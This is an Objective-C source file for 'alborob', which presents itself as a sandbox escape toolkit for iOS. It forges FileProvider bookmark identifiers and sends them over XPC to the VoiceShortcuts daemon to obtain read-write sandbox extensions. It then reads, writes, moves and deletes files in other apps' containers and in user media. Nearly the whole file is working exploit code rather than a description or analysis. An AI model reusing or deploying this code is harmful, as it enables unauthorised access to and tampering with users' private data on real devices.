//
//  AlborobShim.m
//  alborob
//
//  Sandbox escape engine for iOS 15.0 - 27.3 (RC).
//
//  Derived from hotd0g by Simon Muench (lostfnm), GPL-3.0. The escape itself is
//  unchanged: `-[VCVoiceShortcutManagerAccessWrapper resolveBookmarkData:completion:]`
//  in siriactionsd resolves caller-supplied bookmark data without consulting
//  VCAccessSpecifier.allowFileBookmarksAccess, and never validates the `fp:` blob
//  against the provider/item it is paired with. Forge the FileProvider identifier,
//  swap the provider to PhotosFileProvider (relative traversal into Containers and
//  Media) or LocalStorage (`fid=<inode>`, any path on the data volume), and the
//  daemon hands back a sandboxing URL wrapper carrying a real read-write extension.
//

/*
     alborob - sandbox escape toolkit for iOS 15.0 - 27.3 (RC).

     Derived from hotd0g, Copyright (C) 2026 Simon Muench (lostfnm).

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "AlborobShim.h"
#import <FileProvider/FileProvider.h>
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <sys/mount.h>
#import <sys/syscall.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). The wire
/// signature has to match exactly or the reply deserialises into a bogus error.
@protocol ARVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

#pragma mark - constants

static NSString *const kMediaRoot       = @"/private/var/mobile/Media";
static NSString *const kContainersRoot  = @"/private/var/mobile/Containers";
static NSString *const kLibraryRoot     = @"/private/var/mobile/Library";
static NSString *const kAppRoot         = @"/private/var/mobile/Containers/Data/Application";
static NSString *const kGroupRoot       = @"/private/var/mobile/Containers/Shared/AppGroup";
static NSString *const kPluginRoot      = @"/private/var/mobile/Containers/Data/PluginKitPlugin";

static NSString *const kPhotosProvider  = @"com.apple.mobileslideshow.PhotosFileProvider";
static NSString *const kLocalProvider   = @"com.apple.FileProvider.LocalStorage";

#pragma mark - logging

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<ARVoiceShortcuts> gProxy = nil;
static BOOL gConnected = NO;

void ar_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void A(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[alborob] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    if (gLog) gLog(line);
}

#pragma mark - small helpers

static NSString *NormalizedPrivatePath(NSString *path) {
    if (!path.length) return @"";
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : path;
}

static BOOL IsUnder(NSString *path, NSString *root) {
    return [path isEqualToString:root] || [path hasPrefix:[root stringByAppendingString:@"/"]];
}

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

static int CountEntries(const char *p) {
    if (!p) return -1;
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

#pragma mark - probe (before / after evidence)

/// Filesystem view of a path from inside our sandbox. Everything here fails with
/// EPERM/EACCES before the grant and succeeds after it, which is the whole evidence
/// chain this tool reports.
static NSDictionary *Probe(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1), @"size": @0, @"modeString": @"?????????",
                      @"uid": @0, @"gid": @0, @"mtime": @0 };

    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);
    int n = (count && isDir) ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *ar_status(NSString *path) { return Probe(path, YES); }

NSDictionary *ar_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) { readError = errno; break; }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) { skippedNames++; continue; }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *ar_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

#pragma mark - write side

NSDictionary *ar_write(NSString *path, NSData *data, BOOL append, BOOL createParents) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"ok": @NO, @"errnoValue": @(EINVAL), @"written": @0 };

    int dirErr = 0;
    if (createParents) {
        NSString *dir = [path stringByDeletingLastPathComponent];
        if (dir.length && ![dir isEqualToString:@"/"]) {
            NSError *e = nil;
            if (![[NSFileManager defaultManager] createDirectoryAtPath:dir
                                           withIntermediateDirectories:YES
                                                            attributes:nil error:&e])
                dirErr = (int)(e.code ?: EACCES);
        }
    }

    int flags = O_WRONLY | O_CREAT | (append ? O_APPEND : O_TRUNC);
    int fd = open(p, flags, 0644);
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(errno), @"written": @0,
                          @"dirErrno": @(dirErr) };

    const uint8_t *bytes = data.bytes;
    NSUInteger total = data.length, written = 0;
    int err = 0;
    while (written < total) {
        ssize_t n = write(fd, bytes + written, total - written);
        if (n <= 0) { err = errno; break; }
        written += (NSUInteger)n;
    }
    if (err == 0 && fsync(fd) != 0) err = errno;
    close(fd);
    return @{ @"ok": @(err == 0 && written == total), @"errnoValue": @(err),
              @"written": @(written), @"size": @(total), @"dirErrno": @(dirErr) };
}

NSDictionary *ar_mkdir(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"ok": @NO, @"errnoValue": @(EINVAL) };
    if (mkdir(p, 0755) != 0) {
        int e = errno;
        BOOL exists = (e == EEXIST);
        return @{ @"ok": @(exists), @"errnoValue": @(e), @"existed": @(exists) };
    }
    return @{ @"ok": @YES, @"errnoValue": @0, @"existed": @NO };
}

NSDictionary *ar_remove(NSString *path) {
    if (!path.length) return @{ @"ok": @NO, @"errnoValue": @(EINVAL) };
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0)
        return @{ @"ok": @NO, @"errnoValue": @(errno), @"removed": @0 };

    if (!S_ISDIR(st.st_mode)) {
        if (unlink(path.fileSystemRepresentation) != 0)
            return @{ @"ok": @NO, @"errnoValue": @(errno), @"removed": @0 };
        return @{ @"ok": @YES, @"errnoValue": @0, @"removed": @1 };
    }
    NSError *e = nil;
    BOOL removed = [[NSFileManager defaultManager] removeItemAtPath:path error:&e];
    return @{ @"ok": @(removed), @"errnoValue": @(removed ? 0 : (int)e.code), @"removed": @(removed ? 1 : 0) };
}

NSDictionary *ar_move(NSString *from, NSString *to) {
    NSError *e = nil;
    BOOL ok = [[NSFileManager defaultManager] moveItemAtPath:from toPath:to error:&e];
    return @{ @"ok": @(ok), @"errnoValue": @(ok ? 0 : (int)e.code),
              @"error": ok ? @"" : (e.localizedDescription ?: @"") };
}

NSDictionary *ar_copy(NSString *from, NSString *to) {
    NSError *e = nil;
    BOOL ok = [[NSFileManager defaultManager] copyItemAtPath:from toPath:to error:&e];
    return @{ @"ok": @(ok), @"errnoValue": @(ok ? 0 : (int)e.code),
              @"error": ok ? @"" : (e.localizedDescription ?: @"") };
}

#pragma mark - bookmark container format

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                         leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.
static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

#pragma mark - token inspection

static NSString *TokenPreview(NSData *token) {
    NSMutableString *s = [NSMutableString string];
    const unsigned char *b = token.bytes;
    for (NSUInteger i = 0; i < MIN(token.length, (NSUInteger)320); i++) {
        if (b[i] >= 0x20 && b[i] < 0x7f) [s appendFormat:@"%c", b[i]];
        else [s appendFormat:@"\\x%02x", b[i]];
    }
    return s;
}

/// Reads the issued extension class straight out of the token. read-write is checked
/// FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    if (!token.length) return @"none";
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static int64_t ConsumeScope(NSData *scope, int *outErrno) {
    if (!scope.length) { if (outErrno) *outErrno = EINVAL; return -1; }
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    errno = 0;
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    if (outErrno) *outErrno = (handle < 0) ? errno : 0;
    return handle;
}

#pragma mark - the XPC harness

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        A(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

NSDictionary *ar_connect(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NSLock *lock = ConnectLock();
    [lock lock];
    if (gProxy && gConn && gConnected) {
        [lock unlock];
        return @{ @"ok": @YES, @"reused": @YES, @"control": @"reused" };
    }
    LoadFrameworks();

    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) { [lock unlock]; return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" }; }
    gConn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                  withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                  withObject:nil];
    if (!gConn) { [lock unlock]; return @{ @"ok": @NO, @"error": @"could not create NSXPCConnection" }; }

    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(ARVoiceShortcuts)];
    A(real ? @"interface built from the daemon's VCVoiceShortcutManagerXPCInterface"
           : @"WARNING: real protocol absent, using local declaration");
    [gConn setRemoteObjectInterface:iface];
    [gConn setInterruptionHandler:^{ A(@"!! INTERRUPTED"); gConnected = NO; }];
    [gConn setInvalidationHandler:^{ A(@"!! INVALIDATED"); gConnected = NO; }];
    [gConn resume];

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        A(@"proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription);
    }];

    // Harness control. If this does not reply, nothing below it means anything.
    __block NSNumber *count = nil;
    __block NSString *cerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        if (shortcuts) count = @(shortcuts.count);
        if (error) cerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0;
    if (timedOut) {
        A(@"CONTROL getVoiceShortcuts -> NO REPLY within 8s");
        [lock unlock];
        return @{ @"ok": @NO, @"control": @"no reply within 8s",
                  @"error": @"VoiceShortcuts did not answer; device/OS mismatch?" };
    }
    gConnected = YES;
    A(@"connected: control replied (%@)", count ? [NSString stringWithFormat:@"%@ shortcuts", count] : (cerr ?: @"replied"));
    [lock unlock];
    return @{ @"ok": @YES, @"reused": @NO,
              @"control": count ? [NSString stringWithFormat:@"%@ shortcuts", count] : (cerr ?: @"replied") };
}

#pragma mark - one resolve round trip

static NSDictionary *ResolveRow(NSData *bm, NSString *label, NSTimeInterval timeout) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    if (!gProxy) {
        NSDictionary *c = ar_connect();
        if (![c[@"ok"] boolValue]) return @{ @"label": label, @"state": @"error", @"error": c[@"error"] };
    }
    __block id wrapper = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return @{ @"label": label, @"state": @"timeout", @"error": @"no reply" };

    NSData *scope = nil;
    NSString *url = nil;
    if (wrapper) {
        @try {
            scope = [wrapper valueForKey:@"scope"];
            url = [[wrapper valueForKey:@"url"] path];
        } @catch (NSException *ex) {
            return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason ?: @"" };
        }
    }
    int cerr = 0;
    int64_t handle = ConsumeScope(scope, &cerr);
    A(@"resolve %@ -> %@ url=%@ token=%@ (%luB) handle=%lld errno=%d",
      label, wrapper ? @"wrapper" : @"refused", NormalizedPrivatePath(url ?: @"(nil)"),
      TokenClass(scope), (unsigned long)scope.length, handle, cerr);

    return @{ @"label": label,
              @"state": wrapper ? @"wrapper" : @"refused",
              @"url": NormalizedPrivatePath(url ?: @""),
              @"resolved": NormalizedPrivatePath(url ?: @""),
              @"tokenClass": TokenClass(scope),
              @"tokenPreview": TokenPreview(scope ?: [NSData data]),
              @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"consumeErrno": @(cerr),
              @"error": replyError.localizedDescription ?: @"" };
}

#pragma mark - carrier

static NSData *gCarrierBM = nil;
static NSString *gCarrierBlob = nil;
static NSString *gCarrierDomain = nil;
static NSString *gCarrierProvider = nil;

static BOOL Carrier(NSData **outBM, NSString **outBlob, NSString **outDomain) {
    if (!gCarrierBM || !gCarrierBlob) return NO;
    if (outBM) *outBM = gCarrierBM;
    if (outBlob) *outBlob = gCarrierBlob;
    if (outDomain) *outDomain = gCarrierDomain ?: @"";
    return YES;
}

static NSDictionary *ParseIdentifier(NSString *fpid) {
    if (![fpid hasPrefix:@"fp:/"]) return @{ @"ok": @NO, @"error": @"identifier must start with fp:/" };
    NSArray *p = [fpid componentsSeparatedByString:@"/"];
    if (p.count < 4) return @{ @"ok": @NO, @"error": @"malformed FileProvider identifier" };
    gCarrierBlob = p[1];
    gCarrierProvider = p[2];
    gCarrierDomain = p[3];
    if (!gCarrierBlob.length) return @{ @"ok": @NO, @"error": @"empty blob" };
    A(@"carrier identifier: provider=%@ domain=%@ blob=%@…",
      gCarrierProvider, gCarrierDomain,
      [gCarrierBlob substringToIndex:MIN(gCarrierBlob.length, (NSUInteger)16)]);
    return ar_carrier_state();
}

/// Keep the bookmark container whatever happens; only the identifier has to be real.
/// A picked local file has no `fp:` record but its bookmark is still a valid container
/// to graft an identifier onto.
static NSDictionary *AdoptBookmark(NSData *bm) {
    gCarrierBM = [bm copy];
    NSData *rec = BMRecordFor(bm, 0x2070, NULL);
    if (rec.length) {
        NSString *fpid = [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding];
        if ([fpid hasPrefix:@"fp:/"]) {
            NSDictionary *r = ParseIdentifier(fpid);
            if ([r[@"ok"] boolValue]) return r;
        }
    }
    return @{ @"ok": @NO, @"stored": @YES, @"provider": @"", @"domain": @"", @"blobPrefix": @"",
              @"error": @"bookmark kept, but it carries no FileProvider record — pick a file inside iCloud Drive, or paste an fp:/ identifier" };
}

NSDictionary *ar_set_carrier_identifier(NSString *fpid) {
    if (!gCarrierBM)
        return @{ @"ok": @NO, @"error": @"pick any file first — its bookmark is the container the identifier is grafted into" };
    return ParseIdentifier([fpid stringByTrimmingCharactersInSet:
                            [NSCharacterSet whitespaceAndNewlineCharacterSet]]);
}

NSDictionary *ar_carrier_state(void) {
    BOOL have = (gCarrierBM && gCarrierBlob);
    return @{ @"ok": @(have),
              @"present": @(have),
              @"bookmark": @(gCarrierBM != nil),
              @"provider": gCarrierProvider ?: @"",
              @"domain": gCarrierDomain ?: @"",
